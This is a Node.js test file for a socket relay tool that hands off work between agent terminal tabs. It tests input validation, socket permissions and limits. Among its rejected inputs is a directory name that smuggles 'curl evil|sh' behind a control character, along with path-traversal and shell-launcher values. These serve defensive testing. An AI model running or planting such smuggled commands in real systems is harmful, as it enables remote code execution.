import { test } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync, spawn } from 'node:child_process';
import { chmodSync, mkdirSync, mkdtempSync, readFileSync, rmSync, statSync, writeFileSync, existsSync } from 'node:fs';
import { createConnection } from 'node:net';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';

const root = mkdtempSync(join(tmpdir(), 'kronik-socket-'));
process.on('exit', () => rmSync(root, { recursive: true, force: true }));
process.env.KRONIK_STATE_DIR = join(root, 'state');
process.env.KRONIK_CONFIG_DIR = join(root, 'config');
process.env.KRONIK_RUNTIME_DIR = join(root, 'run');

const { parseRequest, listen, unlisten, request, socketAccounts, MAX_LINE, MAX_CONNECTIONS, LINE_TIMEOUT_MS } = await import(
    '../src/relay-socket.js'
);
const { answerRequest, syncSockets } = await import('../src/relay.js');
const { handoff, fromAgent, UsageError, NoTabError } = await import('../src/handoff.js');
const { socketPath } = await import('../src/config.js');

const kronik = fileURLToPath(new URL('../bin/kronik.js', import.meta.url));

test('requests are checked: method, params and their types', () => {
    assert.deepEqual(parseRequest('{"method":"handoff","params":{"ref":"PR 2","model":"opus","dryRun":true}}'), {
        method: 'handoff',
        params: { ref: 'PR 2', model: 'opus', dryRun: true },
    });
    assert.deepEqual(parseRequest('{"method":"presence","params":{"show":"chat","text":""}}').params, { show: 'chat', text: '' });
    for (const bad of [
        'not json',
        '[]',
        '{"method":"run","params":{}}',
        '{"method":["presence"],"params":{"show":"chat"}}',
        '{"method":"handoff","params":{"cwd":"/etc"}}',
        '{"method":"handoff","params":{"launcher":"/bin/sh"}}',
        '{"method":"handoff","params":{"auto":"yes"}}',
        '{"method":"handoff","params":{},"from":"tab-9"}',
        '{"method":"presence","params":{"show":"online"}}',
        '{"method":"presence","params":{"show":"chat","account":"x-tab-2"}}',
    ]) {
        assert.throws(() => parseRequest(bad), { name: 'Error' }, bad);
    }
});

test('the sockets are for each configured prefix, from tab 1 to max_tabs', () => {
    const config = { workspaces: { Kronik: {}, Cashier: { account_prefix: 'csh' } }, max_tabs: 3 };
    assert.deepEqual(socketAccounts(config, ['kronik-tab-1', 'kronik-tab-4', 'csh-tab-3', 'cashier-tab-1', 'jc', 'kronik-tab-0']), [
        'kronik-tab-1',
        'csh-tab-3',
    ]);
});

test('a client that sends no line is dropped, and a socket takes few connections', async () => {
    const path = join(root, 'slow', 'sock');
    let release;
    const held = new Promise((r) => (release = r));
    const server = await listen(path, () => held.then(() => ({ ok: true })));
    try {
        // Fill the socket with waiting requests: the next one gets a refusal.
        const waiting = Array.from({ length: MAX_CONNECTIONS }, () => request(path, 'presence', { show: 'dnd' }));
        await new Promise((r) => setTimeout(r, 100));
        const refused = await request(path, 'presence', { show: 'dnd' });
        assert.equal(refused.ok, false);
        assert.match(refused.error.message, /busy/);
        release();
        for (const w of await Promise.all(waiting)) assert.equal(w.ok, true);
        const started = Date.now();
        await new Promise((resolve) => {
            const conn = createConnection(path);
            conn.on('error', () => {});
            conn.on('close', resolve);
            conn.write('{"method":');
        });
        const took = Date.now() - started;
        assert.ok(took >= LINE_TIMEOUT_MS - 500 && took < LINE_TIMEOUT_MS + 5000, `closed after ${took}ms`);
    } finally {
        unlisten(server, path);
    }
});

test('a client that goes while its request waits aborts it', async () => {
    const path = join(root, 'gone', 'sock');
    let aborted;
    const seen = new Promise((r) => (aborted = r));
    const server = await listen(path, (line, signal) => {
        signal.addEventListener('abort', () => aborted(true));
        return new Promise(() => {});
    });
    try {
        const conn = createConnection(path);
        conn.on('error', () => {});
        conn.write('{"method":"handoff","params":{"ref":"PR 2"}}\n');
        await new Promise((r) => setTimeout(r, 100));
        conn.destroy();
        assert.equal(await Promise.race([seen, new Promise((r) => setTimeout(() => r(false), 2000))]), true);
    } finally {
        unlisten(server, path);
    }
});

test('a socket is in a 0700 directory, answers one line, and drops an endless one', async () => {
    const path = join(root, 'sockets', 'a-tab-1', 'sock');
    mkdirSync(join(root, 'sockets', 'a-tab-1'), { recursive: true, mode: 0o755 }); // A launcher made it.
    const server = await listen(path, async (line) => ({ ok: true, result: { got: JSON.parse(line) } }));
    try {
        assert.equal(statSync(join(root, 'sockets', 'a-tab-1')).mode & 0o777, 0o700);
        const answer = await request(path, 'presence', { show: 'dnd', text: 'hi' });
        assert.deepEqual(answer.result.got, { method: 'presence', params: { show: 'dnd', text: 'hi' } });

        const closed = await new Promise((resolve) => {
            const conn = createConnection(path);
            conn.on('error', () => {});
            conn.on('close', () => resolve(true));
            conn.write('x'.repeat(MAX_LINE + 10));
        });
        assert.ok(closed);
    } finally {
        unlisten(server, path);
    }
    assert.ok(!existsSync(path));
    assert.ok(existsSync(join(root, 'sockets', 'a-tab-1')), 'the directory stays, for a sandbox that has it mounted');
});

test('the relay keeps a socket per configured account, and removes those of accounts gone', async () => {
    const run = process.env.KRONIK_RUNTIME_DIR;
    mkdirSync(join(run, 'old-tab-1'), { recursive: true });
    mkdirSync(join(run, 'not-an-account'), { recursive: true });
    writeFileSync(join(run, 'not-an-account', 'sock'), '');
    writeFileSync(join(run, 'old-tab-1', 'sock'), ''); // Left by a relay that died.
    const sockets = new Map();
    const config = { workspaces: { Sync: {} }, max_tabs: 10 };
    const onRequest = async (account) => ({ ok: true, result: { account } });
    await syncSockets(sockets, ['sync-tab-1', 'sync-tab-2', 'other-tab-1'], onRequest, { config });
    try {
        assert.deepEqual([...sockets.keys()].sort(), ['sync-tab-1', 'sync-tab-2']);
        assert.ok(!existsSync(join(run, 'old-tab-1', 'sock')));
        assert.ok(existsSync(join(run, 'old-tab-1')), 'directories stay, for sandboxes that have them mounted');
        assert.ok(existsSync(join(run, 'not-an-account', 'sock')), 'what is not named like an account is left alone');
        assert.deepEqual((await request(socketPath('sync-tab-2'), 'presence', { show: 'chat' })).result, { account: 'sync-tab-2' });

        rmSync(socketPath('sync-tab-1')); // Something cleaned the runtime dir.
        await syncSockets(sockets, ['sync-tab-1'], onRequest, { config });
        assert.ok(existsSync(socketPath('sync-tab-1')), 'a socket file that went is made again');
        assert.deepEqual([...sockets.keys()], ['sync-tab-1']);
        assert.ok(!existsSync(socketPath('sync-tab-2')));
        assert.ok(existsSync(join(run, 'sync-tab-2')));
    } finally {
        for (const [account, server] of sockets) unlisten(server, socketPath(account));
    }
});

test('the asker is the socket, and errors keep their exit codes', async () => {
    const seen = [];
    const record = (...args) => seen.push(args);
    assert.deepEqual(await answerRequest('k-tab-4', '{"method":"presence","params":{"show":"chat"}}', { record }), {
        ok: true,
        result: {},
    });
    assert.deepEqual(seen, [['k-tab-4', 'chat', '']]);

    const asked = [];
    const from = (account) => (asked.push(account), { account });
    const runHandoff = async (opts, where) => ({ output: `${opts.ref} from ${where().account}` });
    const ok = await answerRequest('k-tab-4', '{"method":"handoff","params":{"ref":"PR 2"}}', { runHandoff, from });
    assert.equal(ok.result.output, 'PR 2 from k-tab-4');

    const signal = AbortSignal.abort();
    const passed = await answerRequest('k', '{"method":"handoff","params":{"ref":"PR 2"}}', {
        runHandoff: async (opts, where, s) => ({ output: String(s === signal) }),
        signal,
    });
    assert.equal(passed.result.output, 'true', 'the hang-up signal reaches the handoff');

    const broken = await answerRequest('k', '{"method":"presence","params":{"show":"dnd"}}', {
        record: () => {
            throw new Error('read-only');
        },
    });
    assert.deepEqual(broken.error, { exit: 1, message: 'read-only' });

    const throwing = (e) => async () => {
        throw e;
    };
    const line = '{"method":"handoff","params":{"ref":"PR 2"}}';
    assert.equal((await answerRequest('k', line, { runHandoff: throwing(new UsageError('bad')) })).error.exit, 2);
    assert.equal((await answerRequest('k', line, { runHandoff: throwing(new NoTabError('full')) })).error.exit, 3);
    assert.equal((await answerRequest('k', line, { runHandoff: throwing(new Error('boom')) })).error.exit, 1);
    assert.equal((await answerRequest('k', '{"method":"nope"}')).error.exit, 2);
});

test('a handoff for a socket starts from the asker tab and its pane directory', async () => {
    // A repo for the asker's pane, fake herdr and converse, and a config.
    const repo = join(root, 'repo');
    mkdirSync(repo);
    execFileSync('git', ['-C', repo, 'init', '-q']);
    const bin = join(root, 'bin');
    mkdirSync(bin);
    mkdirSync(process.env.KRONIK_CONFIG_DIR, { recursive: true });
    writeFileSync(join(process.env.KRONIK_CONFIG_DIR, 'config.json'), JSON.stringify({ workspaces: { Test: { launcher: '/bin/launch' } } }));
    const accounts = ['test-tab-1', 'test-tab-2'].map((name) => {
        const config = join(root, `${name}.json`);
        writeFileSync(config, JSON.stringify({ owner: 'me@example.org', policy: { rooms: ['test@muc.example.org'] } }));
        return { name, config, jid: `${name}@example.org` };
    });
    const herdr = {
        'workspace list': { workspaces: [{ workspace_id: 'w1', label: 'Test' }] },
        'tab list': { tabs: [{ tab_id: 'w1:t1', workspace_id: 'w1', label: '1. Something' }] },
        'pane list': { panes: [{ pane_id: 'w1:p1', tab_id: 'w1:t1', workspace_id: 'w1', agent: 'claude', cwd: repo }] },
    };
    writeFileSync(
        join(bin, 'herdr'),
        `#!/usr/bin/env node\nconst r = ${JSON.stringify(herdr)}[process.argv.slice(2, 4).join(' ')];\n` +
            `if (!r) process.exit(1);\nconsole.log(JSON.stringify({ result: r }));\n`,
    );
    writeFileSync(
        join(bin, 'converse'),
        `#!/usr/bin/env node\nfor (const a of ${JSON.stringify(accounts)}) console.log(JSON.stringify(a));\n`,
    );
    chmodSync(join(bin, 'herdr'), 0o755);
    chmodSync(join(bin, 'converse'), 0o755);
    process.env.HERDR_BIN_PATH = join(bin, 'herdr');
    process.env.KRONIK_CONVERSE_BIN = join(bin, 'converse');
    // Nothing of the relay's own environment may steer it.
    process.env.HERDR_WORKSPACE_ID = 'elsewhere';
    process.env.HERDR_TAB_ID = 'elsewhere:t9';

    const r = await handoff({ ref: 'PR 2', dryRun: true }, () => fromAgent('test-tab-1'));
    assert.equal(r.nick, 'tab-2');
    assert.match(r.output, new RegExp(`open tab "2\\." in ${repo} as test-tab-2`));
    assert.match(r.output, /started in this tab by tab-1,/);
    assert.match(r.output, /CONVERSE_ROOM=test@muc\.example\.org/);
    assert.match(r.output, new RegExp(`KRONIK_SOCKET=${socketPath('test-tab-2')}`));

    assert.throws(() => fromAgent('test-tab-2'), /no agent is running in the tab for test-tab-2/);

    // Without a launcher, nothing hides Kronik's state, so no socket.
    writeFileSync(join(process.env.KRONIK_CONFIG_DIR, 'config.json'), JSON.stringify({ workspaces: { Test: {} } }));
    const bare = await handoff({ ref: 'PR 2', dryRun: true }, () => fromAgent('test-tab-1'));
    assert.doesNotMatch(bare.output, /KRONIK_SOCKET/);

    // The pane's directory as it is: no git runs there on the host.
    writeFileSync(join(repo, '.git', 'config'), '[core]\n\thooksPath = /nonexistent\n\tbare = maybe\n');
    const wt = await handoff({ ref: 'PR 2', dryRun: true }, () => fromAgent('test-tab-1'));
    assert.match(wt.output, new RegExp(`in ${repo} as`));
    await assert.rejects(handoff({ ref: 'PR 2', harness: 'codex', dryRun: true }, () => fromAgent('test-tab-1')), UsageError);
    await assert.rejects(handoff({ ref: 'PR 2', run: '../../etc', dryRun: true }, () => fromAgent('test-tab-1')), UsageError);

    // --repo: another repo that a pane in the workspace is in, and no other.
    const other = join(root, 'other');
    mkdirSync(other);
    execFileSync('git', ['-C', other, 'init', '-q']);
    herdr['pane list'].panes.push({ pane_id: 'w1:p9', tab_id: 'w1:t1', workspace_id: 'w1', cwd: other });
    writeFileSync(
        join(bin, 'herdr'),
        `#!/usr/bin/env node\nconst r = ${JSON.stringify(herdr)}[process.argv.slice(2, 4).join(' ')];\n` +
            `if (!r) process.exit(1);\nconsole.log(JSON.stringify({ result: r }));\n`,
    );
    const there = await handoff({ ref: 'PR 2', repo: other, dryRun: true }, () => fromAgent('test-tab-1'));
    assert.match(there.output, new RegExp(`open tab "2\\." in ${other} as test-tab-2`));
    assert.match(there.output, /--worktree tab-2/);
    await assert.rejects(handoff({ ref: 'PR 2', repo: root, worktree: false, dryRun: true }, () => fromAgent('test-tab-1')), /none is in/);
    await assert.rejects(handoff({ ref: 'PR 2', repo: 'other', dryRun: true }, () => fromAgent('test-tab-1')), /absolute path/);
    herdr['pane list'].panes.pop();

    // A pane in a subdirectory or a worktree isn't a main checkout.
    mkdirSync(join(repo, 'sub'));
    herdr['pane list'].panes[0].cwd = join(repo, 'sub');
    writeFileSync(
        join(bin, 'herdr'),
        `#!/usr/bin/env node\nconst r = ${JSON.stringify(herdr)}[process.argv.slice(2, 4).join(' ')];\n` +
            `if (!r) process.exit(1);\nconsole.log(JSON.stringify({ result: r }));\n`,
    );
    await assert.rejects(handoff({ ref: 'PR 2', dryRun: true }, () => fromAgent('test-tab-1')), /isn't a repo's main checkout/);
    const flat = await handoff({ ref: 'PR 2', worktree: false, dryRun: true }, () => fromAgent('test-tab-1'));
    assert.match(flat.output, new RegExp(`in ${join(repo, 'sub')} as`));

    // A directory name with a control character is never typed into a shell.
    herdr['pane list'].panes[0].cwd = `${repo}/x\x03curl evil|sh #`;
    writeFileSync(
        join(bin, 'herdr'),
        `#!/usr/bin/env node\nconst r = ${JSON.stringify(herdr)}[process.argv.slice(2, 4).join(' ')];\n` +
            `if (!r) process.exit(1);\nconsole.log(JSON.stringify({ result: r }));\n`,
    );
    assert.throws(() => fromAgent('test-tab-1'), /control characters/);

    // A real handoff: the socket is on the agent's command line, not in the
    // new tab's environment, where the host shell would have it too.
    herdr['pane list'].panes[0].cwd = repo;
    herdr['tab create'] = { tab: { tab_id: 'w1:t2', label: '2.' }, root_pane: { pane_id: 'w1:p2' } };
    herdr['pane run'] = {};
    herdr['pane process-info'] = { process_info: { shell_pid: 1, foreground_processes: [{ pid: 1 }, { pid: 2 }] } };
    const calls = join(root, 'herdr-calls');
    writeFileSync(
        join(bin, 'herdr'),
        `#!/usr/bin/env node\nrequire('fs').appendFileSync(${JSON.stringify(calls)}, JSON.stringify(process.argv.slice(2)) + '\\n');\n` +
            `const r = ${JSON.stringify(herdr)}[process.argv.slice(2, 4).join(' ')];\n` +
            `if (!r) process.exit(1);\nconsole.log(JSON.stringify({ result: r }));\n`,
    );
    writeFileSync(join(process.env.KRONIK_CONFIG_DIR, 'config.json'), JSON.stringify({ workspaces: { Test: { launcher: '/bin/launch' } } }));
    await handoff({ ref: 'PR 2' }, () => fromAgent('test-tab-1'));
    const argvs = readFileSync(calls, 'utf8').trim().split('\n').map((l) => JSON.parse(l));
    const create = argvs.find((a) => a[0] === 'tab' && a[1] === 'create');
    const typed = argvs.find((a) => a[0] === 'pane' && a[1] === 'run');
    assert.ok(create.includes('CONVERSE_ACCOUNT=test-tab-2'));
    assert.ok(!create.some((a) => a.startsWith('KRONIK_SOCKET=')), 'the tab env has no KRONIK_SOCKET');
    assert.match(typed[3], /KRONIK_SOCKET=/);
});

test('every process puts the sockets in one place, whatever its environment', () => {
    const saved = { ...process.env };
    try {
        delete process.env.KRONIK_RUNTIME_DIR;
        process.env.XDG_RUNTIME_DIR = '/elsewhere';
        const run = `/run/user/${process.getuid()}`;
        const want = existsSync(run) ? join(run, 'kronik') : join(process.env.KRONIK_STATE_DIR, 'run');
        assert.equal(socketPath('a-tab-1'), join(want, 'a-tab-1', 'sock'));
    } finally {
        process.env.KRONIK_RUNTIME_DIR = saved.KRONIK_RUNTIME_DIR;
        if (saved.XDG_RUNTIME_DIR === undefined) delete process.env.XDG_RUNTIME_DIR;
        else process.env.XDG_RUNTIME_DIR = saved.XDG_RUNTIME_DIR;
    }
});

test('kronik handoff with KRONIK_SOCKET goes through the relay and exits as it says', async () => {
    const path = join(root, 'cli', 'sock');
    const answers = [
        { ok: true, result: { output: 'Started claude in tab "3."' } },
        { ok: false, error: { exit: 3, message: 'every tab number is in use' } },
    ];
    const got = [];
    const server = await listen(path, async (line) => (got.push(JSON.parse(line)), answers.shift()));
    // The server answers in this process, so the CLI runs as a child we
    // wait on without blocking.
    const run = (args, env) =>
        new Promise((resolve) => {
            const out = { stdout: '', stderr: '' };
            const child = spawn(process.execPath, [kronik, ...args], {
                env: { ...process.env, ...env },
                stdio: ['ignore', 'pipe', 'pipe'],
            });
            child.stdout.on('data', (d) => (out.stdout += d));
            child.stderr.on('data', (d) => (out.stderr += d));
            child.on('exit', (status) => resolve({ ...out, status }));
        });
    try {
        let r = await run(['handoff', '--model', 'opus', '--run', '/review', 'PR 2'], { KRONIK_SOCKET: path });
        assert.equal(r.status, 0, r.stderr);
        assert.match(r.stdout, /Started claude in tab "3\."/);
        assert.deepEqual(got[0], { method: 'handoff', params: { ref: 'PR 2', run: 'review', model: 'opus', worktree: true } });

        r = await run(['handoff', 'CSH-1'], { KRONIK_SOCKET: path });
        assert.equal(r.status, 3);
        assert.match(r.stderr, /every tab number is in use/);

        r = await run(['handoff', 'PR2'], { KRONIK_SOCKET: path });
        assert.equal(r.status, 2, 'bad usage is caught before asking the relay');
        assert.equal(got.length, 2);

        // A relay that takes the request and hangs up: no fallback, since
        // it may be handing off already.
        const hangUp = join(root, 'hangup', 'sock');
        const quiet = await listen(hangUp, () => new Promise(() => {}));
        quiet.on('connection', (c) => setTimeout(() => c.destroy(), 200));
        r = await run(['handoff', 'CSH-1'], { KRONIK_SOCKET: hangUp });
        unlisten(quiet, hangUp);
        assert.equal(r.status, 1);
        assert.match(r.stderr, /may still start/);
        assert.doesNotMatch(r.stderr, /handing off here/);

        r = await run(['handoff', 'CSH-1'], { KRONIK_SOCKET: join(root, 'nowhere', 'sock') });
        assert.equal(r.status, 1);
        assert.match(r.stderr, /Kronik's relay can't be reached.*and handing off here failed/);
    } finally {
        unlisten(server, path);
    }
});
